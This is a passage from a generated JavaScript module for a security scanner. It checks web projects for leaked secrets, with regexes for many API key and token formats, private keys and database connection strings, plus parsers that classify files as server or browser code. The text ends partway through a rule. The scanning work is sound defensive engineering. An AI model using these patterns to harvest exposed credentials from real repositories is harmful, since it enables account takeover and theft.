// Built by scripts/build-check.js from src/rules.js. Do not edit; edit the source and rebuild.
// Runs in a Web Worker on sigship.dev/check/ and in Node for the tests. It never touches the network.

// rules.js decodes a JWT payload with Buffer, which browsers do not have. The same call, done with atob.
const Buffer = globalThis.Buffer || {
  from(s, enc) {
    let b64 = String(s);
    if (enc === 'base64url') b64 = b64.replace(/-/g, '+').replace(/_/g, '/');
    const bin = atob(b64 + '='.repeat((4 - (b64.length % 4)) % 4));
    const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
    return { toString: () => new TextDecoder().decode(bytes) };
  },
};

export const VERSION = "0.7.0";

// Every SIGSHIP check lives here. A check is plain data plus one small function.
// Checks only read files. They never call the network and never print a secret.

const CODE = /\.(c|m)?(j|t)sx?$|\.vue$|\.svelte$|\.astro$|\.py$/;
const SERVER_PATH = /(^|\/)(api|server|functions|edge|backend|routes)(\/|$)|route\.(t|j)s$|\.server\.(t|j)sx?$/;
// Tests, samples and docs are not what ships, so the code checks skip them.
const NOT_SHIPPED = /(\.example|\.sample|\.template|\.dist)$|(^|\/)(examples?|samples?|fixtures?|mocks?|tests?|e2e|spec|__tests__|__mocks__|docs?|demo)(\/|$)|\.(test|spec|stories)\.[a-z]+$/i;

const WEB_FRAMEWORK = /^(react|next|vue|nuxt|svelte|@sveltejs\/kit|express|fastify|hono|@nestjs\/core|astro)$/;
const PUBLIC_PREFIX = /\b(?:VITE|NEXT_PUBLIC|REACT_APP|EXPO_PUBLIC)_\w+/;
// An Express, Hono or Fastify entry file outside a server folder still serves requests.
const SERVER_ENTRY = /(^|\/)(server|index|app|main)\.(c|m)?(j|t)s$/;
// new Hono() and new Hono<{ Bindings: Env }>() both start a server, and so do fastify() and Fastify().
// Deno.serve is left out: each Supabase edge function calls it, and one function is not the whole server.
const STARTS_SERVER = /\bexpress\(\)|new Hono\b|\b[fF]astify\(|createServer\(/;

const lineOf = (text, index) => text.slice(0, index).split('\n').length;

// Finds every match of regex in a file. text defaults to the file's own text; pass codeOf(file) to
// skip comments. Both have the same length, so line numbers are the same either way.
function findAll(file, regex, text = file.text) {
  const flags = regex.flags.includes('g') ? regex.flags : regex.flags + 'g';
  return [...text.matchAll(new RegExp(regex.source, flags))].map((m) => ({
    file: file.path,
    line: lineOf(text, m.index),
    match: m,
  }));
}

// ---------- Comments ----------
// A word in a comment is not code: a TODO that says "rate limiting" adds no rate limit, and a
// commented-out policy is not a policy. stripComments blanks comments with spaces, keeping every
// newline, so positions and line numbers do not move. Strings, template strings and regex
// literals are left alone, so a URL such as https://api.openai.com is never cut.

const blank = (chars, from, to) => {
  for (let i = from; i < to; i++) if (chars[i] !== '\n') chars[i] = ' ';
};

function stripJs(text) {
  const out = text.split('');
  const n = text.length;
  let prev = '';
  let i = 0;
  while (i < n) {
    const ch = text[i];
    const next = text[i + 1];
    if (ch === '/' && next === '/') {
      let j = i;
      while (j < n && text[j] !== '\n') j++;
      blank(out, i, j);
      i = j;
      continue;
    }
    if (ch === '/' && next === '*') {
      const end = text.indexOf('*/', i + 2);
      const j = end < 0 ? n : end + 2;
      blank(out, i, j);
      i = j;
      continue;
    }
    if (ch === '"' || ch === "'") {
      let j = i + 1;
      while (j < n && text[j] !== ch && text[j] !== '\n') j += text[j] === '\\' ? 2 : 1;
      i = j + 1;
      prev = ch;
      continue;
    }
    if (ch === '`') {
      let j = i + 1;
      while (j < n && text[j] !== '`') j += text[j] === '\\' ? 2 : 1;
      i = j + 1;
      prev = ch;
      continue;
    }
    // A slash after an operator or an opening bracket starts a regex literal, not a division.
    if (ch === '/' && (prev === '' || /[(,=:[!&|?{};+\-*%<>~^]/.test(prev))) {
      let j = i + 1;
      let inClass = false;
      while (j < n && text[j] !== '\n') {
        const d = text[j];
        if (d === '\\') {
          j += 2;
          continue;
        }
        if (d === '[') inClass = true;
        else if (d === ']') inClass = false;
        else if (d === '/' && !inClass) break;
        j++;
      }
      if (text[j] === '/') {
        j++;
        while (j < n && /[a-z]/i.test(text[j])) j++;
        i = j;
        prev = '/';
        continue;
      }
    }
    if (!/\s/.test(ch)) prev = ch;
    i++;
  }
  return out.join('');
}

function stripPython(text) {
  const out = text.split('');
  const n = text.length;
  let i = 0;
  while (i < n) {
    const ch = text[i];
    if (ch === '#') {
      let j = i;
      while (j < n && text[j] !== '\n') j++;
      blank(out, i, j);
      i = j;
      continue;
    }
    if (ch === '"' || ch === "'") {
      const triple = text.startsWith(ch.repeat(3), i);
      const close = triple ? ch.repeat(3) : ch;
      let j = i + close.length;
      while (j < n && !text.startsWith(close, j) && (triple || text[j] !== '\n')) j += text[j] === '\\' ? 2 : 1;
      i = j + close.length;
      continue;
    }
    i++;
  }
  return out.join('');
}

function stripSql(text) {
  const out = text.split('');
  const n = text.length;
  let i = 0;
  while (i < n) {
    const ch = text[i];
    if (ch === '-' && text[i + 1] === '-') {
      let j = i;
      while (j < n && text[j] !== '\n') j++;
      blank(out, i, j);
      i = j;
      continue;
    }
    if (ch === '/' && text[i + 1] === '*') {
      const end = text.indexOf('*/', i + 2);
      const j = end < 0 ? n : end + 2;
      blank(out, i, j);
      i = j;
      continue;
    }
    if (ch === "'") {
      let j = i + 1;
      while (j < n && text[j] !== "'") j++;
      i = j + 1;
      continue;
    }
    i++;
  }
  return out.join('');
}

// Vue, Svelte, Astro and HTML files: blank <!-- --> comments, then treat each <script> block as JavaScript.
function stripMarkup(text) {
  const out = text.replace(/<!--[\s\S]*?-->/g, (m) => m.replace(/[^\n]/g, ' '));
  return out.replace(/(<script\b[^>]*>)([\s\S]*?)(<\/script>)/gi, (m, open, body, close) => open + stripJs(body) + close);
}

function stripComments(text, path = '') {
  if (/\.py$/i.test(path)) return stripPython(text);
  if (/\.sql$/i.test(path)) return stripSql(text);
  if (/\.(vue|svelte|astro|html?)$/i.test(path)) return stripMarkup(text);
  if (/\.(c|m)?(j|t)sx?$/i.test(path)) return stripJs(text);
  return text;
}

const stripped = new WeakMap();
// The file's text with comments blanked out, worked out once per file.
function codeOf(file) {
  if (!stripped.has(file)) stripped.set(file, stripComments(file.text, file.path));
  return stripped.get(file);
}

// ---------- Imports ----------
// Follows relative, @/ and ~/ imports one level, so a check can see a helper the file uses.
function resolve(dir, spec) {
  const parts = dir ? dir.split('/') : [];
  for (const s of spec.split('/')) {
    if (s === '.' || s === '') continue;
    if (s === '..') parts.pop();
    else parts.push(s);
  }
  return parts.join('/');
}

const EXTENSIONS = ['', '.ts', '.tsx', '.js', '.jsx', '.mjs', '.cjs', '/index.ts', '/index.tsx', '/index.js'];

// The project file a relative, @/ or ~/ import points at, or null for a package or a file not in the project.
function resolveImport(file, spec, byPath) {
  if (!/^(?:\.{1,2}|@|~)\//.test(spec)) return null;
  const dir = file.path.includes('/') ? file.path.slice(0, file.path.lastIndexOf('/')) : '';
  const bases = /^[@~]\//.test(spec) ? [spec.slice(2), `src/${spec.slice(2)}`] : [resolve(dir, spec)];
  for (const base of bases) {
    const hit = EXTENSIONS.map((ext) => byPath.get(base + ext)).find(Boolean);
    if (hit) return hit;
  }
  return null;
}

function importedFiles(file, byPath) {
  const found = [];
  for (const m of codeOf(file).matchAll(/(?:\bfrom\s*|\brequire\(\s*|\bimport\(\s*)['"]((?:\.{1,2}|@|~)\/[^'"]+)['"]/g)) {
    const hit = resolveImport(file, m[1], byPath);
    if (hit) found.push(hit);
  }
  return found;
}

const indexByPath = (files) => new Map(files.map((f) => [f.path, f]));

// Every shipped package.json in a sub-folder, parsed, with its folder: frontend/, apps/web/, packages/api/.
// The root package.json comes from the context instead. Examples, docs and test folders are left out.
function subPackages(files) {
  const out = [];
  for (const f of files) {
    if (!/\/package\.json$/.test(f.path) || NOT_SHIPPED.test(f.path) || /(^|\/)node_modules\//.test(f.path) || f.path.split('/').length > 4) continue;
    try {
      out.push({ dir: f.path.slice(0, -'/package.json'.length), path: f.path, json: JSON.parse(f.text) });
    } catch {
      // A package.json that does not parse is not an app we can judge.
    }
  }
  return out;
}
const inDir = (dir, path) => !dir || path.startsWith(`${dir}/`);
const depNames = (json) => Object.keys({ ...json?.dependencies, ...json?.devDependencies });

// ---------- Reading code ----------
// Small parsers the checks share. They work on codeOf(file), so comments are already blank.

// The index of the quote that closes the string opening at index i. A ' or " string ends at the line's end
// if it is never closed, which keeps an apostrophe in JSX text from swallowing the file.
function skipString(text, i) {
  const q = text[i];
  let j = i + 1;
  while (j < text.length) {
    const c = text[j];
    if (c === '\\') {
      j += 2;
      continue;
    }
    if (c === q || (q !== '`' && c === '\n')) return j;
    if (q === '`' && c === '$' && text[j + 1] === '{') {
      let depth = 0;
      for (j += 1; j < text.length; j += 1) {
        const d = text[j];
        if (d === '"' || d === "'" || d === '`') j = skipString(text, j);
        else if (d === '{') depth += 1;
        else if (d === '}' && (depth -= 1) === 0) break;
      }
    }
    j += 1;
  }
  return j;
}

// The text inside the brackets that open at or after index, skipping brackets inside strings:
// { body, start, end }, where start is the first character inside and end the closing bracket.
function balanced(text, index, open = '{', close = '}') {
  const start = text.indexOf(open, index);
  if (start < 0) return null;
  let depth = 0;
  for (let i = start; i < text.length; i += 1) {
    const ch = text[i];
    if (ch === '"' || ch === "'" || ch === '`') i = skipString(text, i);
    else if (ch === open) depth += 1;
    else if (ch === close && (depth -= 1) === 0) return { body: text.slice(start + 1, i), start: start + 1, end: i };
  }
  return null;
}

// Splits an argument list or an object body at the commas that are not inside brackets or strings.
// Each part keeps its offset in body, so a finding can point at its own line.
function splitTopLevel(body) {
  const parts = [];
  let depth = 0;
  let from = 0;
  for (let i = 0; i < body.length; i += 1) {
    const ch = body[i];
    if (ch === '"' || ch === "'" || ch === '`') i = skipString(body, i);
    else if ('([{'.includes(ch)) depth += 1;
    else if (')]}'.includes(ch)) depth -= 1;
    else if (ch === ',' && depth === 0) {
      parts.push({ text: body.slice(from, i), offset: from });
      from = i + 1;
    }
  }
  if (body.slice(from).trim()) parts.push({ text: body.slice(from), offset: from });
  return parts;
}

// The code inside each ${…} of the template string that opens at index.
function templateExprs(text, index) {
  const exprs = [];
  let j = index + 1;
  while (j < text.length && text[j] !== '`') {
    if (text[j] === '\\') {
      j += 2;
      continue;
    }
    if (text[j] === '$' && text[j + 1] === '{') {
      const from = j + 2;
      let depth = 0;
      for (j += 1; j < text.length; j += 1) {
        const d = text[j];
        if (d === '"' || d === "'" || d === '`') j = skipString(text, j);
        else if (d === '{') depth += 1;
        else if (d === '}' && (depth -= 1) === 0) break;
      }
      exprs.push(text.slice(from, j));
    }
    j += 1;
  }
  return exprs;
}

// A string literal, quoted any way, with nothing filled in.
const STRING_LITERAL = /^\s*(?:'[^'\n]*'|"[^"\n]*"|`[^`$]*`)\s*$/;
const literalValue = (code) => code.trim().slice(1, -1);

// The code with the inside of every string blanked, quotes and ${…} kept, so a match can be checked to start in
// code and not in text: a help message that quotes process.env.JWT_SECRET || "dev" is not a fallback.
function blankStrings(text) {
  const out = text.split('');
  for (let i = 0; i < text.length; i += 1) {
    const q = text[i];
    if (q !== '"' && q !== "'" && q !== '`') continue;
    const end = skipString(text, i);
    if (q === '`') {
      // Keep each ${…}: it is code.
      let depth = 0;
      for (let j = i + 1; j < end; j += 1) {
        if (depth === 0 && text[j] === '$' && text[j + 1] === '{') {
          depth = 1;
          j += 1;
        } else if (depth > 0) {
          if (text[j] === '{') depth += 1;
          else if (text[j] === '}') depth -= 1;
        } else if (text[j] !== '\n') out[j] = ' ';
      }
    } else for (let j = i + 1; j < end; j += 1) if (text[j] !== '\n') out[j] = ' ';
    i = end;
  }
  return out.join('');
}

// ---------- Where code runs ----------
// A file runs on the server, in the browser, or we cannot tell. The checks that care about the difference
// only judge files they can place.

const DIRECTIVE_AT_TOP = (word) => new RegExp(`^(?:\\s|//[^\\n]*\\n|/\\*[\\s\\S]*?\\*/)*['"]use ${word}['"]`);
const USE_SERVER = DIRECTIVE_AT_TOP('server');
const USE_CLIENT = DIRECTIVE_AT_TOP('client');
const isEdgeFunction = (path) => /(^|\/)supabase\/functions\/(?!_)[^/]+\//.test(path);
// Frameworks that render on the server: their app/ and routes/ files are not plain browser code.
const SSR_FRAMEWORK = /^(?:next|nuxt|astro|gatsby|@sveltejs\/kit|@remix-run\/[\w-]+|@react-router\/dev|@tanstack\/(?:react-)?start|@solidjs\/start|@builder\.io\/qwik-city|vike|@redwoodjs\/[\w-]+|@analogjs\/platform)$/;
const SPA_TOOL = /^(?:vite|react-scripts|expo|react-native|parcel|@vitejs\/plugin-[\w-]+)$/;

// The dependencies that apply to a path: those of the deepest package.json above it, else the root's.
function depsFinder(files, rootDeps) {
  const subs = subPackages(files).sort((a, b) => b.dir.length - a.dir.length);
  return (path) => {
    const sub = subs.find((p) => inDir(p.dir, path));
    return sub ? { ...sub.json?.dependencies, ...sub.json?.devDependencies } : rootDeps;
  };
}
const isSpa = (deps) => {
  const names = Object.keys(deps ?? {});
  return names.some((d) => SPA_TOOL.test(d)) && !names.some((d) => SSR_FRAMEWORK.test(d));
};

function isServerFile(f, deps = {}) {
  if (/\.py$/.test(f.path)) return true;
  if (SERVER_PATH.test(f.path) || isEdgeFunction(f.path)) return true;
  if (SERVER_ENTRY.test(f.path) && STARTS_SERVER.test(f.text)) return true;
  if (USE_SERVER.test(f.text) || /import\s+['"]server-only['"]/.test(f.text)) return true;
  if (/(^|\/)(middleware|proxy)\.(c|m)?(j|t)s$/.test(f.path)) return true;
  // In a Next.js app, a file under app/ without 'use client' is a server component or a route.
  if (deps.next && /(^|\/)(src\/)?app\//.test(f.path) && !USE_CLIENT.test(f.text)) return true;
  return false;
}

function isBrowserFile(f, deps = {}) {
  if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path) || /\.(py|astro)$/.test(f.path) || isServerFile(f, deps)) return false;
  // Scripts, database folders and build config never ship to the browser. src/integrations/supabase/, where
  // Lovable keeps the browser's own Supabase client, does.
  if (/(^|\/)(scripts?|prisma|drizzle|migrations?|seeds?|bin|cli|tools)\/|^supabase\/|(^|\/)supabase\/(functions|migrations|seed)\//.test(f.path) || /\.config\.(c|m)?(j|t)s$/.test(f.path)) return false;
  if (USE_CLIENT.test(f.text) || /\.(vue|svelte)$/.test(f.path)) return true;
  if (isSpa(deps) && (/(^|\/)(src|app|components|pages|screens|hooks|lib|services|utils|client|views|features|store|context|contexts|integrations)\//.test(f.path) || (!f.path.includes('/') && /\.(j|t)sx$/.test(f.path)))) return true;
  return /\b(?:useState|useEffect|window\.|document\.|localStorage)\b/.test(codeOf(f)) && !/import\s+['"]server-only['"]/.test(f.text);
}

// ---------- Request values ----------
// Names in a server file that hold what the caller sent: const { a, b } = await req.json(), const q = req.query.q,
// const body = await request.json() and anything read from them later.
const REQ_OBJ = String.raw`(?:req|request|c\.req|ctx\.request|event)`;
const REQ_SOURCE = String.raw`(?:await\s+)?(?:${REQ_OBJ}\.(?:body|query|params|json\(\s*\)|formData\(\s*\)|valid\(\s*['"]\w+['"]\s*\))|JSON\.parse\(\s*${REQ_OBJ}\.body\s*\)|Object\.fromEntries\(\s*(?:await\s+)?\w+)`;

function requestNames(text) {
  const names = new Set();
  const addParts = (list) => {
    for (const part of list.split(',')) {
      const name = part.split(':').pop().split('=')[0].replace('...', '').trim();
      if (/^\w+$/.test(name)) names.add(name);
    }
  };
  for (const m of text.matchAll(new RegExp(String.raw`(?:const|let|var)\s*\{([^}]*)\}\s*=\s*${REQ_SOURCE}`, 'g'))) addParts(m[1]);
  const single = new RegExp(String.raw`(?:const|let|var)\s+(\w+)\s*(?::\s*[\w<>[\]|, ]+)?=\s*(?:${REQ_SOURCE}|(?:await\s+)?${REQ_OBJ}\.(?:query|params|body)\.\w+|(?:await\s+)?${REQ_OBJ}\.(?:param|query|header)\(|\w*[sS]earchParams\.get\(|\w*formData\.get\()`, 'g');
  for (const m of text.matchAll(single)) names.add(m[1]);
  // A name read from a request value is a request value too: const url = body.url, const { url } = body,
  // and items.map((item) => …) over a request list.
  for (let pass = 0; pass < 2; pass += 1) {
    for (const m of text.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*(\w+)(?:\.\w+|\[[^\]]+\])/g)) if (names.has(m[2])) names.add(m[1]);
    for (const m of text.matchAll(/(?:const|let|var)\s*\{([^}]*)\}\s*=\s*(\w+)\s*[;\n]/g)) if (names.has(m[2])) addParts(m[1]);
    for (const m of text.matchAll(/(\w+)\.(?:map|forEach|flatMap|filter)\(\s*\(?\s*(\w+)/g)) if (names.has(m[1])) names.add(m[2]);
  }
  return names;
}

// Whether an expression is a request value: req.body.x, await request.json(), searchParams.get('q'),
// String(req.query.x), or a name from requestNames.
function fromRequest(expr, names) {
  let e = expr.trim().replace(/^\.\.\./, '');
  const unwrap = e.match(/^(?:String|decodeURIComponent)\(\s*([\s\S]*)\)$/);
  if (unwrap) e = unwrap[1].trim();
  if (new RegExp(String.raw`^${REQ_OBJ}\.(?:body|query|params|json\(|formData\()`).test(e) || /^\w*[sS]earchParams\.get\(/.test(e)) return true;
  const head = e.match(/^[A-Za-z_$][\w$]*/)?.[0];
  return Boolean(head && names.has(head));
}

// ---------- Secrets ----------

function isServiceRoleKey(token) {
  try {
    const claims = JSON.parse(Buffer.from(token.split('.')[1], 'base64url').toString('utf8'));
    // supabase-demo marks the public default key that every local Supabase install shares.
    return claims.role === 'service_role' && claims.iss !== 'supabase-demo';
  } catch {
    return false;
  }
}

// [label, pattern, options]. Each key format matches once: an Anthropic, OpenRouter or DeepSeek key is never
// also reported as an OpenAI key. random: the prefix is short enough to start an ordinary name, so the rest
// must look random (a digit and a letter) to count.
const SECRET_PATTERNS = [
  ['an Anthropic API key', /\bsk-ant-[A-Za-z0-9_-]{32,}/],
  ['an OpenRouter API key', /\bsk-or-v1-[a-f0-9]{64}\b/],
  ['a DeepSeek API key', /\bsk-[a-f0-9]{32}\b/],
  ['an OpenAI API key', /\bsk-(?!ant-|or-v1-|[a-f0-9]{32}\b)(?:proj-|svcacct-|admin-)?[A-Za-z0-9_-]{32,}/],
  // Clerk secret keys use the same sk_live_ prefix as Stripe.
  ['a live Stripe or Clerk secret key', /\bsk_live_[0-9A-Za-z]{20,}/],
  ['a live Stripe restricted key', /\brk_live_[0-9A-Za-z]{20,}/],
  ['a webhook signing secret', /\bwhsec_[A-Za-z0-9]{24,}/],
  ['an AWS access key', /\bAKIA[0-9A-Z]{16}\b/],
  ['a GitHub token', /\bgh[pousr]_[A-Za-z0-9]{36,}|\bgithub_pat_[A-Za-z0-9_]{60,}/],
  ['a Slack token', /\bxox[baprs]-(?:[0-9A-Za-z]+-){2,}[0-9A-Za-z-]+/],
  ['a Slack webhook URL', /https:\/\/hooks\.slack\.com\/services\/T[A-Z0-9]+\/B[A-Z0-9]+\/[A-Za-z0-9]{20,}/],
  ['a Discord webhook URL', /https:\/\/(?:ptb\.|canary\.)?discord(?:app)?\.com\/api\/webhooks\/\d+\/[A-Za-z0-9_-]{60,}/],
  ['a Telegram bot token', /\b\d{8,10}:AA[A-Za-z0-9_-]{33}\b/],
  ['a Supabase secret key', /\bsb_secret_[A-Za-z0-9_-]{20,}/],
  ['a Groq API key', /\bgsk_[A-Za-z0-9]{48,}/],
  ['an xAI API key', /\bxai-[A-Za-z0-9]{70,}/],
  ['a Replicate API token', /\br8_[A-Za-z0-9]{35,}/, { random: true }],
  ['a Hugging Face token', /\bhf_[A-Za-z0-9]{30,}/, { random: true }],
  ['a Perplexity API key', /\bpplx-[A-Za-z0-9]{40,}/],
  ['an ElevenLabs API key', /\bsk_[a-f0-9]{48}\b/, { random: true }],
  ['a Resend API key', /\bre_[A-Za-z0-9]{8,}_[A-Za-z0-9]{16,}\b/, { random: true }],
  ['a SendGrid API key', /\bSG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}\b/],
  ['a Mailgun API key', /\bkey-[a-f0-9]{32}\b/, { random: true }],
  ['a Google OAuth client secret', /\bGOCSPX-[A-Za-z0-9_-]{28}\b/],
  ['an npm token', /\bnpm_[A-Za-z0-9]{36}\b/, { random: true }],
  ['a Shopify access token', /\bshp(?:at|ss|ca|pa)_[a-fA-F0-9]{32}\b/],
  ['a Linear API key', /\blin_api_[A-Za-z0-9]{40}\b/],
  ['a Notion token', /\bntn_[A-Za-z0-9]{40,}\b/],
  ['an Airtable token', /\bpat[A-Za-z0-9]{14}\.[a-f0-9]{64}\b/],
  ['a DigitalOcean token', /\bdo[por]_v1_[a-f0-9]{64}\b/],
  // A Google key in browser code is often a Maps key restricted by referrer, so only server code counts, and
  // browser code that sends it to Gemini, where it spends money.
  ['a Google API key', /\bAIza[0-9A-Za-z_-]{35}\b/, { serverOnly: true }],
];
const KEY_PREFIX = /^(?:sk-ant-|sk-or-v1-|sk-(?:proj-|svcacct-|admin-)?|[sr]k_live_|whsec_|AKIA|gh[pousr]_|github_pat_|xox[baprs]-|https:\/\/hooks\.slack\.com\/services\/|https:\/\/(?:ptb\.|canary\.)?discord(?:app)?\.com\/api\/webhooks\/|\d{8,10}:|sb_secret_|gsk_|xai-|r8_|hf_|pplx-|sk_|re_|SG\.|key-|GOCSPX-|npm_|shp(?:at|ss|ca|pa)_|lin_api_|ntn_|pat|do[por]_v1_|AIza)/;
// Placeholders and documented example keys, such as sk-xxxx… and AWS's AKIAIOSFODNN7EXAMPLE.
const fakeKey = (value) => {
  const body = value.replace(KEY_PREFIX, '');
  return /^(.)\1+$/.test(body) || /^(?:your|changeme|replace)/i.test(body) || /EXAMPLE$/.test(value) || /x{12,}|0{12,}/i.test(body);
};
const looksRandom = (value) => {
  const body = value.replace(KEY_PREFIX, '');
  return /\d/.test(body) && /[A-Za-z]/.test(body);
};
// Files meant to be copied or read rather than run: .env.example and its kin, READMEs and other docs.
const TEMPLATE_FILE = /(^|\/)[^/]*\.(?:example|sample|template|dist)$|\.md$/i;
const TEST_ONLY = /(^|\/)(fixtures?|mocks?|tests?|e2e|spec|__tests__|__mocks__)(\/|$)|\.(test|spec|stories)\.[a-z]+$/i;
// In a template, a key that is plainly a stand-in: x's, dots, angle brackets, words like your or example,
// counting runs such as 1234 or abcd, or too few different characters to be random.
const standInKey = (value) =>
  /x{4,}|\.{3}|[<>]|your|here|example|sample|placeholder|dummy|fake|test|changeme|replace|1234|abcd|0000/i.test(value) || new Set(value.replace(KEY_PREFIX, '')).size < 10;
const GEMINI_CONTEXT = /@google\/genai|@google\/generative-ai|GoogleGenerativeAI|GoogleGenAI|generativelanguage\.googleapis\.com/;

const tableName = (raw) => raw.replace(/"/g, '').replace(/^public\./i, '').toLowerCase();

// ---------- Small helpers shared by checks ----------

const firstLine = (file, regex, text) => findAll(file, regex, text)[0]?.line ?? 1;

// openaiApiKey and openai-api-key both become OPENAI_API_KEY, so one set of name rules covers every style.
const snake = (name) => name.replace(/([a-z0-9])([A-Z])/g, '$1_$2').replace(/[^A-Za-z0-9]+/g, '_').toUpperCase();

// Tables and collections behind a public form, where letting anyone add a row is the point: a waitlist,
// a contact or feedback form, a newsletter, sign-ups and leads.
const FORM_TABLE = /(?:^|_)(?:waitlists?|wait_list|waiting_list|contacts?|feedbacks?|newsletters?|signups?|sign_ups|leads?)(?:_(?:entries|messages|requests|submissions|forms?|signups|subscribers|list))?$/;
const isFormTable = (name) => FORM_TABLE.test(snake(name).toLowerCase());
const FORM_INSERT = {
  severity: 3,
  forecast: 'Anyone can add rows here, which a public form needs, but nothing stops a script from filling the table with thousands of junk or abusive entries.',
  fix: 'Keep adding open if the form is public, but limit it: check each field\'s length and format in the policy or a constraint, put a rate limit or captcha on the form, and keep reading, changing and deleting closed.',
};

// Whether an environment variable or config key names a secret. Strong words (secret, private, password,
// service role) always do. A key or token does unless the name marks it as public by design: a publishable or
// anon key, a captcha site key, a maps or Firebase web key, an analytics project key.
function isSecretName(name) {
  const n = snake(name);
  if (/_(?:URL|URI|PATH|ENDPOINT|HEADER|NAME|TTL|EXPIRY|EXPIRES(?:_IN)?|LENGTH|LIMIT|TIMEOUT|ID|PREFIX|FILE|ENABLED|MODE)$/.test(n)) return false;
  if (/^(?:VITE|EXPO_PUBLIC|NEXT_PUBLIC|REACT_APP)_|(?:^|_)(?:PUBLIC|PUBLISHABLE|ANON)(?:_|$)/.test(n)) return false;
  if (/(?:^|_)(?:SECRET|PRIVATE|SERVICE_ROLE|SERVICE_KEY|PASSWORD|PASSWD|ADMIN_(?:API_)?(?:KEY|TOKEN)|PERSONAL_(?:ACCESS_|API_)?(?:KEY|TOKEN))(?:_|$)/.test(n)) return true;
  if (!/(?:^|_)(?:KEY|TOKEN|CREDENTIALS?)(?:_|$)/.test(n)) return false;
  return !/(?:^|_)(?:SITE_KEY|MAPS?|MAPBOX|FIREBASE|POSTHOG|MIXPANEL|AMPLITUDE|SEGMENT|RECAPTCHA|TURNSTILE|HCAPTCHA|REVENUE_?CAT|ONESIGNAL|ALGOLIA_SEARCH|SEARCH_ONLY|INTERCOM|LOGROCKET|PUSHER_(?:APP_)?KEY$)/.test(n);
}

// Blanks each block that only relays an upstream 429, such as if (res.status === 429) { return … 429 … }, keeping
// every position, so an upstream "Rate limits exceeded" message is not taken for a limit on this route's own callers.
function stripRelays(text) {
  let out = text;
  for (const m of text.matchAll(/if\s*\(\s*[\w.?]+\.(?:status|statusCode|code)\s*===?\s*429\s*\)\s*/g)) {
    const at = m.index + m[0].length;
    const end = text[at] === '{' ? (balanced(text, at)?.end ?? text.length - 1) + 1 : text.indexOf(';', at) + 1 || text.length;
    out = out.slice(0, m.index) + out.slice(m.index, end).replace(/[^\n]/g, ' ') + out.slice(end);
  }
  return out;
}

const RULES = [
  {
    id: 'secret-in-code',
    severity: 1,
    title: 'A live secret is sitting in your code',
    forecast: 'Someone reads it from your repo or your JavaScript bundle, and the bill or the data breach arrives before you do.',
    fix: 'Rotate this key now, because it is already exposed. Move it to a server-side environment variable, read it only from server code, and remove it from the code.',
    run({ files }) {
      const out = [];
      // A real-looking key in .env.example or a README is milder: it may be a sample, but if it is real it is public.
      const inTemplate = {
        severity: 3,
        title: 'A real-looking key is in a template file',
        forecast: 'Everyone who copies the template or reads the README gets this key. If it is a real key, it is already public.',
        fix: 'If this key is real, rotate it now. Replace it with a placeholder such as your-key-here, and keep real keys only in a .env file that git ignores.',
      };
      for (const f of files) {
        const template = TEMPLATE_FILE.test(f.path) && !TEST_ONLY.test(f.path);
        if (!template && (NOT_SHIPPED.test(f.path) || /\.md$/i.test(f.path))) continue;
        const report = (hit, what, value) => {
          if (!template) return out.push({ file: hit.file, line: hit.line, detail: `${what} Value hidden.` });
          if (!standInKey(value)) out.push({ file: hit.file, line: hit.line, detail: `A real-looking key in a template file. ${what} Value hidden.`, ...inTemplate });
        };
        for (const [label, regex, opts = {}] of SECRET_PATTERNS) {
          if (opts.serverOnly && !SERVER_PATH.test(f.path) && !(CODE.test(f.path) && GEMINI_CONTEXT.test(f.text))) continue;
          for (const hit of findAll(f, regex)) {
            if (fakeKey(hit.match[0]) || (opts.random && !looksRandom(hit.match[0]))) continue;
            report(hit, `Looks like ${label}.`, hit.match[0]);
          }
        }
        for (const hit of findAll(f, /eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/)) {
          if (isServiceRoleKey(hit.match[0])) report(hit, 'A Supabase service_role key. It bypasses row level security.', hit.match[0]);
        }
      }
      return out;
    },
  },
  {
    id: 'private-key-in-code',
    severity: 1,
    title: 'A private key is committed',
    forecast: 'Anyone with a copy of the repo can act as your server: sign login tokens, use your Google or Firebase project as an admin, or call the service the key belongs to.',
    fix: 'Revoke this key with its provider and create a new one. Keep the new key in a server environment variable or a secret manager, and add the file to .gitignore. Deleting the file later does not remove it from git history.',
    run({ files }) {
      // The key's first line of base64 must follow the header, raw or as \n inside a JSON string.
      const key = /-----BEGIN (?:RSA |EC |DSA |OPENSSH |ENCRYPTED |PGP )?PRIVATE KEY(?: BLOCK)?-----(?:\\[rn]|\s)+([A-Za-z0-9+/=]{40,})/;
      const out = [];
      for (const f of files) {
        // A .env file is the env-file-committed finding; a key for a local HTTPS dev server unlocks nothing.
        if (NOT_SHIPPED.test(f.path) || /\.md$/i.test(f.path) || /(^|\/)\.env/.test(f.path) || /localhost|127\.0\.0\.1|snakeoil|self-?signed/i.test(f.path)) continue;
        for (const hit of findAll(f, key)) {
          // A stand-in such as AAAA… or a short run repeated has too few different characters to be a key.
          if (new Set(hit.match[1].slice(0, 64)).size < 10) continue;
          const serviceAccount = /"type"\s*:\s*"service_account"/.test(f.text);
          out.push({ file: hit.file, line: hit.line, detail: serviceAccount ? 'A Google or Firebase service account key, which has admin rights to the project. Value hidden.' : 'A private key. Value hidden.' });
        }
      }
      return out;
    },
  },
  {
    id: 'db-password-in-code',
    severity: 1,
    title: 'A database password is written in the code',
    forecast: 'Anyone who reads the repo can connect straight to your database and read or delete everything, past every check your app makes.',
    fix: 'Change the database password now. Read the connection string from an environment variable such as DATABASE_URL in server code, and remove it from the code.',
    run({ files }) {
      const connection = /\b(postgres(?:ql)?|mysql2?|mariadb|mongodb(?:\+srv)?|rediss?|amqps?|mssql|sqlserver):\/\/([^\s:@/'"`]*):([^\s@/'"`]+)@([^\s/:'"`?,]+)/;
      // Template stand-ins and the default passwords of local containers.
      const standIn = /^(?:\$\{|\$\w|<|\[|%|\{\{|\*+$|x+$|\.+$|password|pass|passwd|pwd|secret|changeme|postgres|root|admin|example|test|user|mysecretpassword|your[-_]?password)/i;
      // A database on this computer, in docker compose or on a private network is not reachable from the internet.
